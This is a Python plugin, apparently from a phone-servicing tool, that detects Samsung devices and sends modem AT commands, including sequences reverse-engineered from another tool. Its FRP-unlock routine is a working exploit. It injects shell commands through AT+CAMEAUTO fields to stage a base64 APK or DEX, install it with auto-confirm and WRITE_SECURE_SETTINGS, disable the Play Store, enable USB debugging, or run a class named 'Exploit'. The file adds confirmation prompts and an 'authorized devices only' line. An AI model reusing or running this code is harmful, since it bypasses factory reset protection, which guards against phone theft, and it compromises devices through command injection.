"""Samsung plugin: detection, AT info/console and native ADB tools."""
from __future__ import annotations

import base64
import gzip
import hashlib
import re
import time
from pathlib import Path

from turboflash.core.models import (
    BackendKind,
    DeviceMode,
    DeviceSummary,
    OperationContext,
    OperationResult,
    OperationSpec,
    RiskLevel,
)
from turboflash.device.adb import ADB_INFO_KEYS, AdbClient
from turboflash.device.samsung_at import (
    AT_FRP_PRELUDE,
    FRP_UNLOCK_AT_SEQUENCE,
    SamsungAtError,
    SamsungModemSession,
    classify_frp_state,
)
from turboflash.device.windows import samsung_pnp_entries
from turboflash.plugins.base import Plugin

# Recovered from the dynamically unpacked UltimateSams.exe v1.2 function at VA 0x72a088
# (RVA 0x32a088, CODE section). Each command was confirmed as a direct absolute string
# reference in the unpacked code; see reverse-engineering/reports/dynamic-unpacking.md.
ADB_AT_SEQUENCE: list[str] = [
    "AT+KSTRINGB=0,3",
    "AT+DUMPCTRL=1,0",
    "AT+DEBUGLVC=0,5",
    "AT+SWATD=0",
    "AT+ACTIVATE=0,0,0",
    "AT+SWATD=1",
    "AT+DEBUGLVC=0,5",
]

AT_CANONICAL = {
    "MN": "Model", "MODEL": "Model", "MODELNAME": "Model",
    "VER": "Software", "SW": "Software", "SWVER": "Software", "VERSION": "Software",
    "CSC": "Product", "PRODUCT": "Product", "PRODUCTCODE": "Product",
    "IMEI": "IMEI",
    "SN": "Serial", "SERIAL": "Serial", "SERIALNO": "Serial",
    "UNIQID": "UniqueId", "UNIQ_ID": "UniqueId", "UNIQUEID": "UniqueId",
}


def parse_at_response(raw: str) -> dict[str, str]:
    """Best-effort parser for Samsung modem AT responses; raw text is always returned separately."""
    parsed: dict[str, str] = {}
    text = raw or ""
    # Drop echoed AT commands and final OK/ERROR tokens.
    lines: list[str] = []
    for line in text.replace("\r", "\n").split("\n"):
        s = line.strip()
        if not s:
            continue
        if re.fullmatch(r"AT[+A-Za-z0-9_=?]*", s, re.IGNORECASE):
            continue
        if s.upper() in {"OK", "ERROR", "COMMAND NOT SUPPORTED"}:
            continue
        lines.append(s)

    # Pattern 1: key: value or key=value tokens (also across comma-separated values).
    tokens: list[str] = []
    for line in lines:
        cleaned = re.sub(r"^\+?[A-Za-z0-9_]+:\s*", "", line) if re.match(r"^\+[A-Za-z0-9_]+:\s*", line) else line
        # If the cleaned line still contains multiple KEY:VALUE pairs, split them conservatively.
        if len(re.findall(r"[A-Za-z_][A-Za-z0-9_ ]{1,20}\s*[:=]", cleaned)) > 1:
            tokens.extend(cleaned.split(","))
        else:
            tokens.append(cleaned)
    for token in tokens:
        m = re.match(r"^\s*\(?\d*\)?\s*([A-Za-z_][A-Za-z0-9_ ]{0,24})\s*[:=]\s*(.*?)\s*$", token)
        if not m:
            continue
        key_raw = m.group(1).strip()
        value = m.group(2).strip()
        if not value or value.upper() in {"OK", "ERROR"}:
            continue
        key_norm = re.sub(r"[^A-Z0-9]", "", key_raw.upper())
        name = AT_CANONICAL.get(key_norm) or key_raw
        if name not in parsed:
            parsed[name] = value
    return parsed


def send_at_command(port: str, command: str, wait: float = 1.5,
                    serial_factory=None) -> tuple[bool, str, str]:
    """Open the COM port, send one AT line, return (ok, raw_response, error)."""
    command = (command or "").strip()
    if not command:
        return False, "", "Empty AT command"
    session = SamsungModemSession(port, serial_factory=serial_factory)
    try:
        session.open()
        resp = session.send(command, wait=wait)
        return bool(resp.bytes_received > 0 and resp.terminal != "ERROR"), resp.raw, resp.error
    except Exception as exc:  # serial errors, permission errors, missing pyserial
        return False, "", str(exc)
    finally:
        session.close()


class SamsungPlugin(Plugin):
    id = "samsung"
    name = "Samsung"
    description = "Samsung modem/ADB detection and servicing helpers (UltimateSams workflow reference)."

    def __init__(self, settings, at_serial_factory=None):
        super().__init__(settings)
        self.at_serial_factory = at_serial_factory

    def _adb(self) -> AdbClient:
        return AdbClient(dll_dirs=self.settings.usb_dll_dirs())

    def _make_at_session(self, port: str) -> SamsungModemSession:
        return SamsungModemSession(port, serial_factory=self.at_serial_factory)

    def operations(self) -> list[OperationSpec]:
        return [
            OperationSpec("read_info_at",
                          "Read info via AT (experimental)",
                          "Send AT + AT+DEVCONINFO to the Samsung modem COM port (inferred from UltimateSams logs) and show the raw response. No ADB/FRP state is changed.",
                          self.id, RiskLevel.SAFE, BackendKind.NATIVE, experimental=True),
            OperationSpec("enable_adb_at",
                          "Enable ADB via recovered AT sequence (experimental)",
                          "Sends the 7-command Samsung modem AT sequence recovered from the unpacked UltimateSams.exe (function 0x72a088): KSTRINGB, DUMPCTRL, DEBUGLVC, SWATD, ACTIVATE, SWATD, DEBUGLVC. No FRP partition is touched; check the phone screen for the ADB authorization prompt afterwards.",
                          self.id, RiskLevel.CAUTION, BackendKind.NATIVE, requires_confirmation=True, experimental=True),
            OperationSpec("frp_unlock_at",
                          "FRP unlock via AT sequence (experimental)",
                          "Sends ATE0 and the recovered 8-command FRP table (SWATD, DEVCONINFO, VERSNAME, FRPUNLCK, ACTIVATE) over one persistent Samsung modem session, classifies lock/unlock tokens, and optionally stages a user-supplied local APK/DEX via recovered AT+CAMEAUTO commands. No payload bytes are bundled or downloaded; success requires an explicit UNLOCK/UNLOCKED token.",
                          self.id, RiskLevel.DESTRUCTIVE, BackendKind.NATIVE, requires_confirmation=True, experimental=True),
            OperationSpec("at_command",
                          "Send AT command",
                          "Send a user-entered AT command to the Samsung modem COM port. You are responsible for the command; raw request/response is logged.",
                          self.id, RiskLevel.CAUTION, BackendKind.NATIVE, requires_confirmation=True, experimental=True),
            OperationSpec("adb_info",
                          "ADB info",
                          "List ADB devices and read Samsung build/CSC properties from an authorized ADB device.",
                          self.id, RiskLevel.SAFE, BackendKind.NATIVE),
            OperationSpec("adb_reboot",
                          "ADB reboot",
                          "Reboot an ADB-authorized Samsung device into system, recovery, or download mode.",
                          self.id, RiskLevel.CAUTION, BackendKind.NATIVE, requires_confirmation=True),
            OperationSpec("frp_guide",
                          "FRP workflow notes",
                          "Show the observed UltimateSams FRP flow, prerequisites, and what remains unverified in TurboFlash.",
                          self.id, RiskLevel.SAFE, BackendKind.GUIDE),
        ]

    def detect(self) -> list[DeviceSummary]:
        results: list[DeviceSummary] = []
        # ADB devices
        adb = self._adb()
        for dev in adb.devices():
            manufacturer = adb.getprop(dev.serial, "ro.product.manufacturer") if dev.state == "device" else ""
            model = adb.getprop(dev.serial, "ro.product.model") if dev.state == "device" else dev.model
            details = {
                "transport": "adb",
                "serial": dev.serial,
                "state": dev.state,
                "manufacturer": manufacturer,
                "model": model or dev.model,
                "product": dev.product,
                "adb_backend": adb.backend,
            }
            label = model or dev.model or dev.serial
            results.append(DeviceSummary(
                plugin=self.id, mode=DeviceMode.ADB if dev.state == "device" else DeviceMode.UNKNOWN,
                summary=f"ADB ({dev.state}): {label}" + (f" [{manufacturer}]" if manufacturer else ""),
                serial=dev.serial, details=details))

        # Samsung USB / modem PnP
        for entry in samsung_pnp_entries():
            name = entry["name"]
            com = entry["com_port"]
            low = name.lower()
            if com and ("modem" in low or "6860" in entry["pnp_device_id"].lower()):
                mode = DeviceMode.NORMAL
                summary = f"Samsung modem on {com}: {name}"
            elif "download" in low or "odin" in low:
                mode = DeviceMode.DOWNLOAD
                summary = f"Samsung download/unknown: {name}"
            else:
                mode = DeviceMode.UNKNOWN
                summary = f"Samsung USB: {name}"
            details = dict(entry)
            details["transport"] = "usb"
            results.append(DeviceSummary(self.id, mode, summary, serial=entry["pnp_device_id"], details=details))

        if not results:
            results.append(DeviceSummary(self.id, DeviceMode.NONE,
                                         "No Samsung ADB/Modem devices detected."))
        return results

    def _first_modem_port(self) -> str:
        for entry in samsung_pnp_entries():
            if entry.get("com_port"):
                return entry["com_port"]
        return str(self.settings.adv("samsung_default_port", "") or "").strip()

    def _at_operation(self, ctx: OperationContext, command: str, show_parsed: bool) -> OperationResult:
        port = ctx.get("port") or self._first_modem_port()
        if not port:
            return OperationResult.failure("No Samsung modem COM port found. Pass a port such as COM9.")
        if ctx.dry_run:
            return OperationResult.success(f"Dry run: would send {command!r} to {port}",
                                           {"port": port, "command": command})
        ctx.log(f"Opening {port} and sending {command!r}")
        ctx.progress(20, "Sending AT command")
        wait_s = max(0.3, self.settings.adv_int("samsung_at_wait_ms", 1500) / 1000.0)
        ok, raw, err = send_at_command(port, command, wait=wait_s)
        if not ok:
            return OperationResult.failure(f"AT command failed on {port}: {err}", {"port": port, "command": command})
        ctx.progress(90, "Parsing response")
        parsed = parse_at_response(raw) if show_parsed else {}
        ctx.log(f"Raw response: {raw.strip()!r}")
        data = {"port": port, "command": command, "raw": raw, "parsed": parsed}
        msg = f"Response received on {port} ({len(raw.strip())} chars)."
        if parsed:
            msg += " Parsed fields: " + ", ".join(f"{k}={v}" for k, v in parsed.items())
        return OperationResult.success(msg, data)

    def _enable_adb_at(self, ctx: OperationContext) -> OperationResult:
        if not ctx.confirmed():
            return OperationResult.failure("Confirmation required: pass confirm=CONFIRM after reviewing the AT sequence warning.")
        port = ctx.get("port") or self._first_modem_port()
        if not port:
            return OperationResult.failure("No Samsung modem COM port found. Pass a port such as COM9.")
        if ctx.dry_run:
            return OperationResult.success(
                f"Dry run: would send {len(ADB_AT_SEQUENCE)} recovered AT commands to {port}",
                {"port": port, "sequence": list(ADB_AT_SEQUENCE)})
        results: list[dict] = []
        total = len(ADB_AT_SEQUENCE)
        wait_s = max(0.3, self.settings.adv_int("samsung_at_wait_ms", 1500) / 1000.0)
        for idx, cmd in enumerate(ADB_AT_SEQUENCE, 1):
            if ctx.cancelled():
                return OperationResult.failure("Cancelled before completing the AT sequence.", {"port": port, "results": results})
            ctx.progress(int((idx - 1) / total * 100), f"Sending {idx}/{total}: {cmd}")
            ok, raw, err = send_at_command(port, cmd, wait=wait_s)
            entry = {"command": cmd, "ok": ok, "raw": raw, "error": err}
            results.append(entry)
            ctx.log(f"[{idx}/{total}] {cmd} -> {(raw or '').strip()!r}" + (f" ERROR: {err}" if err else ""))
            if not ok:
                return OperationResult.failure(
                    f"AT sequence stopped at command {idx}/{total} ({cmd}): {err}",
                    {"port": port, "results": results})
            time.sleep(0.3)
        ctx.progress(100, "AT sequence sent")
        return OperationResult.success(
            f"Recovered AT sequence sent to {port} ({total} commands). Check the phone screen: authorize USB debugging if prompted, then refresh devices and use ADB info/reboot.",
            {"port": port, "sequence": list(ADB_AT_SEQUENCE), "results": results})

    # ------------------------------------------------------------ native FRP AT
    @staticmethod
    def _clean_payload_pin(raw: str) -> str:
        return (raw or "").strip().lower()

    def _prepare_frp_payload(self, ctx: OperationContext) -> tuple[dict | None, str]:
        raw = ctx.get("payload_path").strip().strip('"')
        expected = self._clean_payload_pin(ctx.get("payload_sha256"))
        if not raw:
            if expected:
                return None, "payload_path is required when payload_sha256 is supplied."
            return None, ""
        kind = (ctx.get("payload_kind", "apk").strip().lower() or "apk")
        if kind not in {"apk", "dex"}:
            return None, "payload_kind must be 'apk' or 'dex'."
        if not re.fullmatch(r"[0-9a-f]{64}", expected):
            return None, "payload_sha256 must be a 64-character SHA-256 hex digest when payload_path is supplied."
        path = Path(raw).expanduser()
        if not path.is_file():
            return None, f"Payload file not found: {raw}"
        try:
            data = path.read_bytes()
        except OSError as exc:
            return None, f"Could not read payload file: {exc}"
        if not data:
            return None, f"Payload file is empty: {raw}"
        actual = hashlib.sha256(data).hexdigest()
        if actual != expected:
            return None, f"Payload SHA-256 mismatch: expected {expected}, got {actual}."
        return {
            "path": str(path),
            "kind": kind,
            "bytes": len(data),
            "sha256": actual,
        }, ""

    @staticmethod
    def _build_frp_payload_commands(payload: dict) -> list[str]:
        data = Path(payload["path"]).read_bytes()
        kind = payload["kind"]
        encoded = base64.b64encode(gzip.compress(data, mtime=0)).decode("ascii")
        target_txt = "/data/log/adb.txt" if kind == "apk" else "/data/log/classes.txt"
        chunk_size = 512
        commands: list[str] = []
        for index, offset in enumerate(range(0, len(encoded), chunk_size)):
            chunk = encoded[offset:offset + chunk_size]
            operator = ">" if index == 0 else ">>"
            commands.append(
                f"AT+CAMEAUTO=0,1,0,2,/;echo -n '{chunk}' {operator} {target_txt};")
        if kind == "apk":
            commands.extend([
                "AT+CAMEAUTO=0,1,0,2,/;cat /data/log/adb.txt | base64 -d | gzip -dc > /data/log/adb.apk;",
                f"AT+CAMEAUTO=0,1,0,2,/;pm disable com.android.vending && cat /data/log/adb.apk | "
                f"pm install -S {len(data)} -i PrePackageInstaller --bypass-low-target-sdk-block && "
                "setprop persist.sys.auto_confirm 1 && "
                "pm grant com.adb android.permission.WRITE_SECURE_SETTINGS && "
                "am broadcast -n com.adb/.Adb && "
                "am broadcast -a com.android.server.ACTION_USBDEBUG_ENABLED;",
                "AT+CAMEAUTO=0,1,0,2,/;rm -f /data/log/adb.txt /data/log/adb.apk;",
            ])
        else:
            commands.extend([
                "AT+CAMEAUTO=0,1,0,2,/;cat /data/log/classes.txt | base64 -d | gzip -dc > /data/log/classes.dex;",
                "AT+CAMEAUTO=0,1,0,2,/;app_process -Djava.class.path=/data/log/classes.dex "
                "/system/bin --nice-name=Exploit Exploit;",
                "AT+CAMEAUTO=0,1,0,2,/;rm -f /data/log/classes.txt;",
            ])
        return commands

    def _op_frp_unlock_at(self, ctx: OperationContext) -> OperationResult:
        if not ctx.confirmed():
            return OperationResult.failure(
                "Confirmation required: pass confirm=CONFIRM after reviewing the destructive Samsung FRP AT warning.")
        token = ctx.get("frp_token", "").strip().upper()
        if token != "FRP_AT":
            return OperationResult.failure(
                "Typed confirmation token required: set frp_token=FRP_AT to run the Samsung FRP AT sequence.")
        port = ctx.get("port") or self._first_modem_port()
        if not port:
            return OperationResult.failure("No Samsung modem COM port found. Pass a port such as COM9.")
        payload, payload_err = self._prepare_frp_payload(ctx)
        if payload_err:
            return OperationResult.failure(payload_err)
        sequence = [AT_FRP_PRELUDE, *FRP_UNLOCK_AT_SEQUENCE]
        wait_s = max(0.3, self.settings.adv_int("samsung_at_wait_ms", 1500) / 1000.0)
        payload_summary = None
        payload_command_count = 0
        if payload is not None:
            payload_command_count = len(self._build_frp_payload_commands(payload))
            payload_summary = {**payload, "staged": False, "command_count": payload_command_count}
        plan = {
            "port": port,
            "sequence": sequence,
            "frp_token_ok": True,
            "payload": payload_summary,
            "steps": [
                "open one persistent Samsung modem COM session",
                f"send {len(sequence)} recovered AT commands and classify OK/ERROR/lock-state tokens",
                "optionally stage the local SHA-256-verified payload via AT+CAMEAUTO commands",
            ],
        }
        if ctx.dry_run:
            return OperationResult.success(
                "Dry run: Samsung FRP AT plan prepared; no COM port or device access performed.", plan)

        session = self._make_at_session(port)
        responses: list[dict] = []
        all_tokens: list[str] = []
        try:
            session.open()
            total = len(sequence)
            for index, cmd in enumerate(sequence, 1):
                if ctx.cancelled():
                    return OperationResult.failure(
                        "Cancelled before completing the Samsung FRP AT sequence.",
                        {"port": port, "responses": responses})
                ctx.progress(int((index - 1) / total * 70), f"AT {index}/{total}: {cmd}")
                resp = session.send(cmd, wait=wait_s, cancel=ctx.cancelled)
                entry = resp.to_dict()
                responses.append(entry)
                all_tokens.extend(resp.matched_tokens)
                ctx.log(f"[{index}/{total}] {cmd} -> terminal={resp.terminal} tokens={resp.matched_tokens} "
                        f"raw={(resp.raw or '').strip()!r}")
                if not resp.ok:
                    return OperationResult.failure(
                        f"Samsung FRP AT sequence stopped at command {index}/{total} ({cmd}): {resp.error}",
                        {"port": port, "responses": responses, "frp_state": classify_frp_state(all_tokens)})

            frp_state = classify_frp_state(all_tokens)
            payload_stage: dict = {"supplied": payload is not None, "staged": False, "commands": [], "responses": []}
            if payload is not None:
                ctx.progress(75, "Staging user-supplied payload via AT commands")
                commands = self._build_frp_payload_commands(payload)
                stage_errors: list[str] = []
                for cmd_index, cmd in enumerate(commands, 1):
                    if ctx.cancelled():
                        return OperationResult.failure(
                            "Cancelled during Samsung payload staging.",
                            {"port": port, "responses": responses, "frp_state": frp_state,
                             "payload": {**payload, "staged": False, "command_count": len(commands)},
                             "payload_stage": payload_stage})
                    resp = session.send(cmd, wait=wait_s, cancel=ctx.cancelled)
                    entry = resp.to_dict()
                    payload_stage["responses"].append(entry)
                    ctx.log(f"[payload {cmd_index}/{len(commands)}] {cmd[:120]}… -> terminal={resp.terminal}")
                    if not resp.ok:
                        stage_errors.append(f"{cmd_index}/{len(commands)}: {resp.error}")
                        break
                payload_stage["staged"] = not stage_errors and bool(payload_stage["responses"])
                payload_stage["commands"] = len(commands)
                payload_stage["error"] = stage_errors[0] if stage_errors else ""
                if stage_errors:
                    return OperationResult.failure(
                        f"Samsung payload staging failed at command {stage_errors[0]}.",
                        {"port": port, "responses": responses, "frp_state": frp_state,
                         "payload": {**payload, "staged": False, "command_count": len(commands)},
                         "payload_stage": payload_stage})
                ctx.progress(95, "Payload staging commands sent")

            data = {
                "port": port,
                "sequence": sequence,
                "responses": responses,
                "matched_tokens": all_tokens,
                "frp_state": frp_state,
                "frp_unlocked": frp_state == "unlocked",
                "at_attempted": True,
                "payload": payload_summary,
                "payload_stage": payload_stage,
                "payload_supplied": bool(payload_stage.get("supplied")),
                "payload_staged": bool(payload_stage.get("staged")),
            }
            if frp_state == "unlocked":
                msg = f"Samsung FRP reports unlocked after AT sequence on {port}."
                if payload_stage.get("staged"):
                    msg += " User-supplied payload staging commands were also sent."
                return OperationResult.success(msg, data)
            if payload is not None:
                return OperationResult.failure(
                    f"AT sequence completed on {port}, but FRP state is '{frp_state}' and no unlock token was observed "
                    "after staging the supplied payload. Hardware verification is still pending; not claiming success.",
                    data)
            return OperationResult.failure(
                f"AT sequence completed on {port}; FRP state is '{frp_state}'. No payload/helper was supplied, "
                "so the flow stopped cleanly without claiming unlock.",
                data)
        except SamsungAtError as exc:
            return OperationResult.failure(
                f"Samsung FRP AT failed on {port}: {exc}",
                {"port": port, "responses": responses, "frp_state": classify_frp_state(all_tokens)})
        finally:
            session.close()

    def run(self, op_id: str, ctx: OperationContext) -> OperationResult:
        adb = self._adb()
        if op_id == "read_info_at":
            return self._at_operation(ctx, "AT+DEVCONINFO", show_parsed=True)
        if op_id == "enable_adb_at":
            return self._enable_adb_at(ctx)
        if op_id == "frp_unlock_at":
            return self._op_frp_unlock_at(ctx)
        if op_id == "at_command":
            if not ctx.confirmed():
                return OperationResult.failure("Confirmation required: pass confirm=CONFIRM after reviewing the AT command warning.")
            cmd = ctx.get("command").strip()
            if not cmd:
                return OperationResult.failure("No AT command provided.")
            return self._at_operation(ctx, cmd, show_parsed=False)
        if op_id == "adb_info":
            devices = adb.devices()
            if not devices:
                return OperationResult.failure("No ADB devices found." + ("" if adb.available else f" adb not available: {adb.path}"))
            serial = ctx.get("serial") or next((d.serial for d in devices if d.state == "device"), devices[0].serial)
            dev = next((d for d in devices if d.serial == serial), None)
            if dev is None:
                return OperationResult.failure(f"ADB device not found: {serial}")
            if dev.state != "device":
                return OperationResult.failure(f"ADB device {serial} is in state '{dev.state}', not 'device'.")
            props = adb.getprops(serial, ADB_INFO_KEYS)
            data = {"serial": serial, "state": dev.state, "attributes": dev.attributes, "properties": props}
            model = props.get("ro.product.model") or dev.model or serial
            return OperationResult.success(f"ADB info for {model}: " + ", ".join(f"{k}={v}" for k, v in props.items()), data)
        if op_id == "adb_reboot":
            if not ctx.confirmed():
                return OperationResult.failure("Confirmation required: pass confirm=CONFIRM to reboot the device.")
            target = ctx.get("target", "system").strip().lower() or "system"
            if target not in {"system", "recovery", "download"}:
                return OperationResult.failure("Invalid target; use system, recovery, or download.")
            devices = adb.devices()
            serial = ctx.get("serial") or next((d.serial for d in devices if d.state == "device"), "")
            if not serial:
                return OperationResult.failure("No ADB-authorized device found for reboot.")
            if ctx.dry_run:
                return OperationResult.success(f"Dry run: would run adb -s {serial} reboot {target if target != 'system' else ''}".strip(),
                                               {"serial": serial, "target": target})
            res = adb.reboot(serial, "" if target == "system" else target)
            if not res.ok:
                return OperationResult.failure(f"ADB reboot failed: {res.output or res.error}")
            return OperationResult.success(f"Reboot command sent to {serial} ({target}).", {"serial": serial, "target": target})
        if op_id == "frp_guide":
            guide = (
                "UltimateSams v1.2 observed workflow (from bundled logs):\n"
                "1. The phone exposes a Samsung modem: USB VID 04E8, PID 6860, friendly name 'SAMSUNG Mobile USB Modem #N' on COMx.\n"
                "2. 'FRP Bypass [Enable ADB]' reads phone info over that modem port, prints 'Enabling ADB...OK', then waits for an ADB device.\n"
                "3. Other methods (2024 USA, Android 16 2025, Open YouTube, Custom Link, Exynos/MTK/UART FRP) are not implemented in TurboFlash; the external fallback launcher has been removed.\n"
                "\nTurboFlash status:\n"
                "- Native: USB/COM/ADB detection, experimental AT info read, AT console, ADB info/reboot (native ADB-over-USB with RSA auth).\n"
                "- Recovered by dynamic unpacking (memory dump of the running unpacked process): the 7-command AT enable-ADB sequence in function 0x72a088, plus the AT table used by the Android 16 exploit flow (AT+SWATD=0, AT+DEVCONINFO, AT+VERSNAME=3,2,3, AT+FRPUNLCK=3,0,0, AT+ACTIVATE=0,0,0, AT+SWATD=1).\n"
                "- Native 'Enable ADB via recovered AT sequence' sends the 7-command ADB-enabling sequence; it is experimental and still needs hardware verification.\n"
                "- Native 'FRP unlock via AT sequence' sends ATE0 + the recovered 8-command table and classifies UNLOCK/LOCK/ACTIVATE tokens. It stops cleanly without a success claim when no unlock token is observed. Optional local user-supplied APK/DEX payload staging is SHA-256 verified and sent through recovered AT+CAMEAUTO commands; no UMT payload bytes are bundled/downloaded.\n"
                "- Not implemented / dropped: bundled Android 16 payload/exploit assets, Custom Link, Open YouTube, 2024 USA, Exynos/MTK download-mode FRP. No external fallback launcher is invoked.\n"
                "\nOnly service devices you own or are authorized to repair."
            )
            return OperationResult.success("FRP workflow notes", {"guide": guide})
        return OperationResult.failure(f"Unknown Samsung operation: {op_id}")
